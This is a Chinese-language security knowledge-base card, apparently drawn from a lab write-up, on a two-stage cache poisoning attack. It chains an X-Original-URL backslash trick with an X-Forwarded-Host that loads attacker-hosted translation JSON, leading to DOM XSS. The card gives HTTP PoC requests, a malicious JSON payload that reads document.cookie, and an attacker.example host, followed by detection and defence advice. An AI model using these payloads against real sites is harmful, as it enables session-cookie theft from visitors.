---
id: web-generic-cache-poisoning-original-url-backslash-combined-json-lang-xss
title: 组合缓存投毒：X-Original-URL 用 /setlang\cn 反斜杠绕过 Set-Cookie 不可缓存，再投毒 X-Forwarded-Host 的 JSON 翻译数据落地 XSS
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-combined-original-url-backslash-json-lang
tags:
- web
- cache-poisoning
- x-original-url
- x-forwarded-host
- dom-xss
- json
- multi-stage
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1187
  verified_at: '2026-12-13T20:35:13+08:00'
  notes: '已对照原文全文与12张图核验（实验6）：X-Original-URL: /setlang\cn 返回 302 Location: /setlang/cn 且无 Set-Cookie（图10）、X-Forwarded-Host 投毒 /?localized=1 的 data.host（图11）、cn.translations 中 View details 注入 svg onload 的恶意 JSON 与 CORS * 头均与原文一致；反斜杠转斜杠绕过 Set-Cookie 的 Trick 如实记录。与既有单级未键头投毒、X-Forwarded-Scheme 多头部卡为 related 非同链。未验证点：未在实验环境复跑；缓存键是否含 lang Cookie 系按原文请求推断。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-original-url-backslash-combined-json-lang-xss/
draft: false
kb_aliases:
- 组合缓存投毒
- X-Original-URL 反斜杠技巧
- setlang 缓存投毒
- 语言切换缓存投毒
- JSON 翻译数据投毒
---

## 一句话结论

当站点语言由页面 JS 从 `data.host` 指定的 JSON 翻译数据渲染、语言切换接口 `/setlang/<lang>` 会返回 `Set-Cookie` 导致响应不可缓存时，可以组合两处投毒：先用未键的 `X-Original-URL: /setlang\cn`（反斜杠代替斜杠）让前端把受害者强制跳转到中文且不产生 `Set-Cookie`，使 302 响应可被缓存；再向 `/?localized=1` 发送未键的 `X-Forwarded-Host: <攻击者>`，让页面 JS 从攻击者服务器取回含 `<svg onload=alert(document.cookie)>` 的 cn 翻译 JSON 并经 DOM 渲染执行——两级缓存把全站访客变成“中文 + 恶意翻译数据”的组合，触发 XSS。

## 原理

- **页面渲染逻辑**：站点支持语言切换，语言来自页面 JS 从后端读取的 JSON；选择语言后会访问 `/setlang/<lang>` 设置 Cookie；主页 JS 结合 Cookie 语言值与 JSON 翻译表渲染页面文案。
- **第一级投毒（强制语言）**：`X-Original-URL` 是未键头，可让前端按指定路径重写/跳转。若直接 `X-Original-URL: /setlang/cn`，该请求的响应带 `Set-Cookie`，缓存组件不会缓存带 Set-Cookie 的响应，投毒不持久；改用 `X-Original-URL: /setlang\cn`（`\` 代替 `/`），浏览器/前端会先把 `\` 归一化为 `/` 再处理，从而不产生 `Set-Cookie`，302 响应即可入缓存并把访问者导向中文。
- **第二级投毒（恶意翻译数据）**：`X-Forwarded-Host` 不在缓存键中，但决定页面内联 JS 的 `data.host`；页面 JS 从 `//<data.host>/...json` 拉取翻译数据。向 `/?localized=1` 发送 `X-Forwarded-Host: attacker`（并带 `lang=cn` Cookie 模拟目标语言），响应被缓存后，访客页面会从攻击者服务器取 JSON。
- **攻击者 JSON**：在 `cn.translations` 中把某个会渲染到页面的键（如 `"View details"`）设为 `<svg onload=alert(document.cookie)>`；页面把翻译值写入 DOM（innerHTML 等 sink）时执行脚本。`en` 等默认语言可能做了过滤或不可注入，因此必须先把受害者强制切到可注入语言——这就是两级投毒需要配合的原因。
- **缓存放大与维持**：两处响应都允许缓存（`Cache-Control` 可缓存、无 Set-Cookie）；后端巡检/真实用户每分钟访问页面会把投毒版本反复取回，缓存 TTL 内所有访客受影响；缓存过期后可重复投毒。

## 触发条件

- 站点存在语言切换接口（形如 `/setlang/<lang>`），且切换会设置语言 Cookie。
- `X-Original-URL` 与 `X-Forwarded-Host` 均不属于缓存键（Vary 未覆盖），且会分别影响跳转路径与 JSON 数据源域名。
- 目标页面可被缓存；语言 JSON 由页面 JS 跨源获取，客户端把翻译字段写入 HTML sink（innerHTML 等）。
- 攻击者服务器可访问并返回 `Access-Control-Allow-Origin: *` 的 JSON；至少一种非默认语言（如 cn）的翻译字段未做强过滤、可注入标签。
- 只有默认语言会渲染页面时（例如巡检用户只访问英文），需要第一级投毒先强制其切到可注入语言，两级缺一不可。

## 利用步骤

1. 用 Param Miner 找可利用的未键头：确认 `X-Forwarded-Host` 影响页面 `data.host`、`X-Original-URL` 影响跳转路径，且均不进缓存键。
2. 分析 JS：确认 JSON 中哪些语言/字段会被写入 innerHTML；确认默认语言不可注入、其它语言可注入。
3. 部署恶意 JSON（攻击者服务器，带 `Access-Control-Allow-Origin: *`）：
   ```json
   {
     "en": {"name": "English"},
     "cn": {
       "name": "a",
       "translations": {
         "Return to list": "123",
         "View details": "<svg onload=alert(document.cookie)>",
         "Description:": "456"
       }
     }
   }
   ```
4. 第一级投毒：向主页发送 `X-Original-URL: /setlang\cn`（注意是反斜杠），确认返回 302 且无 `Set-Cookie`、响应带缓存头；重放/等待使该跳转入缓存。
5. 第二级投毒：向 `/?localized=1` 发送 `X-Forwarded-Host: <攻击者主机>`（Cookie 带 `lang=cn` 以匹配缓存键），使含攻击者 `data.host` 的页面上缓存；持续重放两个投毒请求防止缓存过期。
6. 受害者访问主页 → 被缓存 302 导向 `/setlang/cn` 设置中文 → 再访问 `/?localized=1` 从缓存拿到恶意 `data.host` → 浏览器拉取攻击者 JSON，翻译字段注入 DOM 执行 XSS。

## PoC

```http
# 第一级：缓存强制跳转（反斜杠避免 Set-Cookie）
GET / HTTP/1.1
Host: target
X-Original-URL: /setlang\cn
```

```text
HTTP/1.1 302 Found
Location: /setlang/cn
Cache-Control: max-age=30
X-Cache: hit
```

```http
# 第二级：缓存恶意 data.host（带 lang=cn 匹配缓存键）
GET /?localized=1 HTTP/1.1
Host: target
Cookie: lang=cn
X-Forwarded-Host: attacker.example
```

攻击者 JSON 响应头：

```text
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Access-Control-Allow-Origin: *
```

原文在实验环境用 Burp 持续对两个页面发送投毒请求，等待后端巡检用户访问后触发；`X-Original-URL: /setlang\cn` 返回 `Location: /setlang/cn` 且无 `Set-Cookie`，第二级响应中 `data.host` 被替换为攻击者域名。

## 变体与关联

- 变体：第一级也可用其它“路径重写/跳转”未键头（如 `X-Rewrite-URL`）；反斜杠技巧可扩展到任何“跳转响应因 Set-Cookie 不可缓存”的场景。
- 变体：第二级 JSON 字段可为任意客户端 HTML sink（innerHTML、模板插值）；也可用于篡改页面文案（内容完整性攻击）。
- 关联：[[web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss]]（单一未键头 + JSON 数据源的 DOM-XSS 形态）、[[web-generic-cache-poisoning-multi-header-scheme-host-redirect-js]]（多头部组合的 302/tracking.js 投毒）、[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]。
- 边界：缓存键覆盖 `X-Original-URL`/`X-Forwarded-Host` 或 Vary 包含 Cookie 时失效；`/setlang/<lang>` 直接带 Set-Cookie 且无其他绕过路径时第一级失败；翻译 JSON 在客户端被转义/不使用 innerHTML 时第二级无效；攻击者 JSON 被 CORS/CSP 拦截时失败。

## 检测与防御

- 检测：请求出现 `X-Original-URL`/`X-Forwarded-Host` 且路径含反斜杠、目标为语言切换接口；缓存中出现带外部 `data.host` 的页面或重定向；浏览器对第三方 JSON 的跨源请求与 `Access-Control-Allow-Origin: *` 响应；同一来源高频重放投毒请求。
- 防御：缓存键纳入所有影响响应的头（Vary/Cache-Key），对不可信头一律忽略；带 Set-Cookie 的响应禁止缓存；跳转目标与语言参数做白名单；客户端对翻译 JSON 使用 textContent/转义并禁止内联脚本；部署 CSP（connect-src/script-src）限制第三方数据源。
